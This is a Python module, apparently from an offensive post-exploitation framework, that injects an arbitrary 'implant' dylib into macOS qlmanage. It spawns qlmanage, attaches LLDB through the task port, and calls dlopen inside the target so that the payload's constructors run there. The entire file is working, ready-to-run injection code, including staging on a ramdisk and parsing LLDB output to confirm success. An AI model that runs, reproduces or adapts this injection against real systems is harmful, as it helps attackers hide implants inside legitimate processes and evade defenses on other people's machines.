#!/usr/bin/env python3
"""Load a dylib into qlmanage.

qlmanage does not carry the hardened runtime, so a same uid process may
attach to its task port (task_for_pid). This module starts an isolated
qlmanage, attaches LLDB to it and evaluates `dlopen(<dylib>, RTLD_NOW)`
inside the target. The payload constructors then run inside the qlmanage
process. If the payload constructor calls exit(N), qlmanage exits with N
right after the load and LLDB reports "exited with status = N". Otherwise
dlopen returns a handle and the expression prints it. The target is
killed afterwards, so qlmanage never completes its real work.

Run directly:
    python3 modules/post/migrate/qlmanage.py /tmp/implant.dylib

Run via framework:
    python3 9bites_framework.py run post/migrate/qlmanage dylib=/tmp/implant.dylib

Call from a module:
    from ninebites import run_module
    run_module("post/migrate/qlmanage", dylib="/tmp/implant.dylib")
"""

import os
import re
import stat
import subprocess
import sys
import tempfile
import time

sys.path.insert(
    0,
    os.path.join(os.path.dirname(os.path.abspath(__file__)),
                 "..", "..", "..", "lib"),
)
sys.dont_write_bytecode = True

from ninebites import ramdisk
from ninebites import (
    LLDB,
    QLMANAGE,
    log_info,
    log_success,
    log_warning,
    module_output,
)

NAME = "qlmanage"
DESCRIPTION = "Inject `dylib` into a qlmanage process via task port (LLDB)."
AUTHOR = "Frederick Kaludis (@Coiffeur0x90)"

TIMEOUT = 90
MACHO_MAGICS = (
    b"\xca\xfe\xba\xbe", b"\xca\xfe\xba\xbf",  # fat
    b"\xfe\xed\xfa\xce", b"\xfe\xed\xfa\xcf",  # 32-bit
    b"\xce\xfa\xed\xfe", b"\xcf\xfa\xed\xfe",  # 64-bit
)
# LLDB output markers: the target died from the payload constructor's
# exit(N), or the expression returned a non-NULL dlopen handle.
EXITED_RE = re.compile(r"exited with status = (\d+)")
HANDLE_RE = re.compile(r"\$0 = (0x[0-9a-f]+)")


def _check_dylib(dylib):
    raw = str(dylib).strip()
    if len(raw) >= 2 and raw[0] == raw[-1] and raw[0] in "\"'":
        raw = raw[1:-1]  # defensive: strip leftover matching quotes
    if not raw:
        raise ValueError("dylib is required, e.g. dylib=/tmp/implant.dylib")
    try:
        path = os.path.realpath(raw)
    except (TypeError, ValueError, OSError) as e:
        raise ValueError(f"invalid dylib path {raw!r}: {e}")
    try:
        info = os.lstat(path)
    except OSError:
        raise ValueError(f"dylib not found: {raw}")
    if not stat.S_ISREG(info.st_mode):
        raise ValueError(f"dylib is not a regular file: {path}")
    try:
        with open(path, "rb") as handle:
            head = handle.read(4)
    except OSError as e:
        raise ValueError(f"dylib is not readable: {e}")
    if head not in MACHO_MAGICS:
        raise ValueError(f"dylib is not a Mach-O image: {path}")
    return path


@module_output(NAME)
def run(dylib=""):
    try:
        path = _check_dylib(dylib)
    except ValueError as e:
        log_warning(f"qlmanage dylib: {e}")
        return {"ok": False, "error": str(e)}

    for tool, label in ((QLMANAGE, "qlmanage"), (LLDB, "lldb")):
        if not os.path.isfile(tool) or not os.access(tool, os.X_OK):
            error = f"{label} is not available at {tool}"
            log_warning(f"qlmanage dylib: {error}")
            return {"ok": False, "error": error}

    # The path is embedded in an LLDB expression string -> escape it.
    expr_path = path.replace("\\", "\\\\").replace('"', '\\"')
    log_info(
        f"qlmanage dylib: task-port injecting {path} into a spawned "
        "qlmanage via LLDB expr dlopen"
    )
    try:
        mountpoint, _created = ramdisk.ensure_ramdisk()
        with tempfile.TemporaryDirectory(
            prefix="9bites-ql-", dir=mountpoint
        ) as tmp:
            doc = os.path.join(tmp, "doc.txt")
            with open(doc, "w", encoding="utf-8") as handle:
                handle.write("9bites qlmanage task-port trigger\n")
            target = subprocess.Popen(
                [QLMANAGE, "-p", doc],
                stdin=subprocess.DEVNULL,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
            try:
                time.sleep(2)
                if target.poll() is not None:
                    raise RuntimeError(
                        f"qlmanage exited before attach (rc="
                        f"{target.returncode})"
                    )
                proc = subprocess.run(
                    [
                        LLDB, "--batch", "-p", str(target.pid),
                        "-o", f'expr (void *)dlopen("{expr_path}", 2)',
                        "-o", "process detach",
                        "-o", "quit",
                    ],
                    capture_output=True,
                    text=True,
                    timeout=TIMEOUT,
                    check=False,
                )
            finally:
                if target.poll() is None:
                    target.kill()
                target.wait()
    except (OSError, RuntimeError, subprocess.TimeoutExpired) as e:
        log_warning(f"qlmanage dylib: {e}")
        return {"ok": False, "dylib": path, "error": str(e)}

    output = (proc.stdout or "") + (proc.stderr or "")
    exited = EXITED_RE.search(output)
    handle = HANDLE_RE.search(output)
    loaded = exited is not None or (
        handle is not None and handle.group(1) != "0x0"
    )
    result = {
        "ok": loaded,
        "dylib": path,
        "target": QLMANAGE,
        "target_pid": target.pid,
        "ramdisk": mountpoint,
        "dylib_loaded": loaded,
        "returncode": proc.returncode,
        "output": proc.stdout,
        "stderr": proc.stderr,
    }
    if loaded:
        if exited is not None:
            log_success(
                f"qlmanage dylib: {path} injected into qlmanage (pid "
                f"{target.pid}) via task port. Payload constructor exited "
                f"the target with code {exited.group(1)}"
            )
            result["note"] = (
                "payload constructor called exit(); target stopped right "
                "after the dlopen"
            )
            result["target_exit"] = int(exited.group(1))
        else:
            log_success(
                f"qlmanage dylib: {path} dlopen()ed inside qlmanage (pid "
                f"{target.pid}) via task port, handle {handle.group(1)}"
            )
            result["note"] = "dlopen returned a handle inside the target"
    else:
        log_warning(
            f"qlmanage dylib: task-port injection into qlmanage failed: "
            f"{output.strip()[-300:]}"
        )
        result["error"] = output.strip()[-300:] or f"lldb rc {proc.returncode}"
    return result


if __name__ == "__main__":
    run(dylib=sys.argv[1] if len(sys.argv) > 1 else "")
